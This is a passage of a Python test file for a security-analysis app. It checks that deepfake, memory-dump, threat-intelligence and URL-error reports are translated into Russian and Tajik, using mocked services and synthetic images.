        if item["source"] in {"static", "yara"} and item["evidence"] and "bits/byte" not in item["evidence"]:
            assert ru.tev(item["evidence"]) == item["evidence"] or "/ content:" in item["evidence"]


def _png(text_chunks=None, extra=b""):
    rng = np.random.default_rng(3)
    info = PngImagePlugin.PngInfo()
    for key, value in (text_chunks or {}).items():
        info.add_text(key, value)
    buf = io.BytesIO()
    Image.fromarray((rng.random((90, 120, 3)) * 255).astype("uint8")).save(buf, "PNG", pnginfo=info)
    return buf.getvalue() + extra


def _jpeg():
    rng = np.random.default_rng(4)
    buf = io.BytesIO()
    Image.fromarray((rng.random((90, 120, 3)) * 255).astype("uint8")).save(buf, "JPEG")
    return buf.getvalue()


def test_media_reports_read_in_russian_and_tajik(monkeypatch):
    texts, allowed = [], set()
    images = [_jpeg(), _png({"parameters": "a cat\nSteps: 20, Sampler: Euler a, CFG scale: 7"}),
              _png({"Software": "Adobe Photoshop 2024"}, extra=b"c2pa jumb"),
              _png(extra=b"http://cv.iptc.org/newscodes/digitalsourcetype/trainedAlgorithmicMedia")]
    for data in images:
        result = asyncio.run(deepfake_service.analyze_image_bytes(data, "picture.png"))  # vision model unreachable
        texts += report_texts(result)
        allowed |= evidence_of(result)
    for flag in (True, False):
        monkeypatch.setattr(deepfake_service, "analyze_image_with_ollama", fake_ollama({
            "is_deepfake": flag, "risk_level": "high" if flag else "low", "explanation": "Odd ear shape.",
            "indicators": [{"name": "Warped ear", "severity": "medium", "evidence": "left ear"}] if flag else []}))
        result = asyncio.run(deepfake_service.analyze_image_bytes(_jpeg(), "face.jpg"))
        texts += report_texts(result)
        allowed |= evidence_of(result) | {"Odd ear shape.", "Warped ear"}
    assert_reads_in_both_languages(texts, allowed)
    assert TR["ru"].te("Model risk high (capped at medium)") == "Риск по модели: высокий (не выше уровня «средний»)"


def test_memory_reports_read_in_russian_and_tajik():
    texts = []
    for name in memguard.SAMPLES:
        texts += report_texts(memguard.analyze_csv(memguard.sample_path(name).read_bytes(), name))
    benign = memguard.sample_path("sample_benign.csv").read_text(encoding="utf-8").splitlines()
    header, row = benign[0], benign[1].split(",")
    row[3] = "abc"
    texts += report_texts(memguard.analyze_csv(f"{header}\n{','.join(row)}\n".encode(), "edited.csv"))
    for bad in (b"", b"a,b\n1,2\n", b"\xff\xfe\x00bad", header.encode() + b"\n"):
        with pytest.raises(ValueError) as caught:
            memguard.parse_csv(bad)
        texts.append(str(caught.value))
    columns = set(header.split(","))
    assert_reads_in_both_languages(texts, columns)


def test_threat_intel_reports_read_in_russian_and_tajik():
    texts = []

    def lookup(raw, registry=None, handler=None, providers=None):
        async def go():
            transport = httpx.MockTransport(handler or (lambda request: httpx.Response(500)))
            async with httpx.AsyncClient(transport=transport) as client:
                return await ti_service.lookup_indicator(raw, providers, client=client, registry=registry,
                                                         cache=TTLCache(), timeout=2)
        return asyncio.run(go())

    texts += report_texts(lookup("192.168.1.10"))
    texts += report_texts(lookup("printer.local"))
    texts += report_texts(lookup("example-domain.com"))  # no keys configured in tests
    full = {"virustotal": VirusTotalProvider(api_key=VT_KEY), "abuseipdb": AbuseIPDBProvider(api_key=ABUSEIPDB_KEY),
            "urlhaus": URLhausProvider(api_key=ABUSECH_KEY)}
    texts += report_texts(lookup(IP_DE, full, ip_upstream({"malicious": 0, "harmless": 80, "undetected": 5}, "NL", 92, 300, "DE")))
    texts += report_texts(lookup(IP_DE, full, ip_upstream({"malicious": 3, "suspicious": 2, "harmless": 60}, "NL", 40, 12, "DE")))
    texts += report_texts(lookup(IP_DE, {"abuseipdb": AbuseIPDBProvider(api_key=ABUSEIPDB_KEY)},
                                 abuseipdb_handler(0, 0, whitelisted=True)))
    texts += report_texts(lookup(IP_DE, {"exploding": ExplodingProvider()}))
    texts += report_texts(lookup(IP_DE, {"virustotal": VirusTotalProvider(api_key=VT_KEY)}, lambda r: httpx.Response(429)))
    texts += report_texts(lookup(IP_DE, {"virustotal": VirusTotalProvider(api_key=VT_KEY)}, lambda r: httpx.Response(403)))
    texts += report_texts(lookup("d41d8cd98f00b204e9800998ecf8427e", full, providers=["abuseipdb"]))
    for raw in ("", "a b", "ftp://example.com/x", "example.com/path", "x" * 3000, "http://[::1", "http://localhost:99999/"):
        try:
            normalize_indicator(raw)
        except InvalidIndicator as exc:
            texts.append(str(exc))
    allowed = {"VirusTotal", "AbuseIPDB", "URLhaus (abuse.ch)", "Exploding", "RuntimeError"}
    assert_reads_in_both_languages(texts, allowed)


def test_api_error_messages_read_in_russian_and_tajik():
    texts = []
    for bad in ("", "   ", "ftp://example.com/", "http://", "x" * 3000, "http://exa mple.com:99999/"):
        try:
            url_service.parse_url(bad)
        except ValueError as exc:
            texts.append(str(exc))
    for data in (b"not an image", b""):
        with pytest.raises(ValueError) as caught:
            asyncio.run(deepfake_service.analyze_image_bytes(data or b"\x00", "x.png"))
        texts.append(str(caught.value))
    assert len(texts) >= 5
    assert_reads_in_both_languages(texts)


# ── The interface uses the translator for these texts ──────────────────────────
def test_reports_pass_engine_texts_through_the_translator():
    for snippet in ("esc(te(f.title))", "esc(te(f.detail))", "esc(te(c.name))", "esc(te(c.detail))",
                    "esc(te(d.explanation))", "esc(te(p.error))", "te(c.summary || c.agreement || '')",
                    "toast(te(err.message), 'error')", "esc(te(i.headline) || '-')", "te(f.detected_type)",
                    "te(d.ml.scope)", "(l.indicators || []).map(te)"):
        assert snippet in APP_JS, snippet
    # Evidence and the user's own input are marked so the page translator never touches them.
    assert '<span class="finding-evidence" data-i18n-skip>${esc(tev(f.evidence))}</span>' in APP_JS
    assert '<div class="highlighted-text" data-i18n-skip>' in APP_JS and "data-i18n-skip title=\"${esc(i.input_data)}\"" in APP_JS
    assert "const { t, tf, te, tev } = window.CSI18N;" in APP_JS
    assert "window.CSI18N = { t, tf, te, tev," in I18N_JS
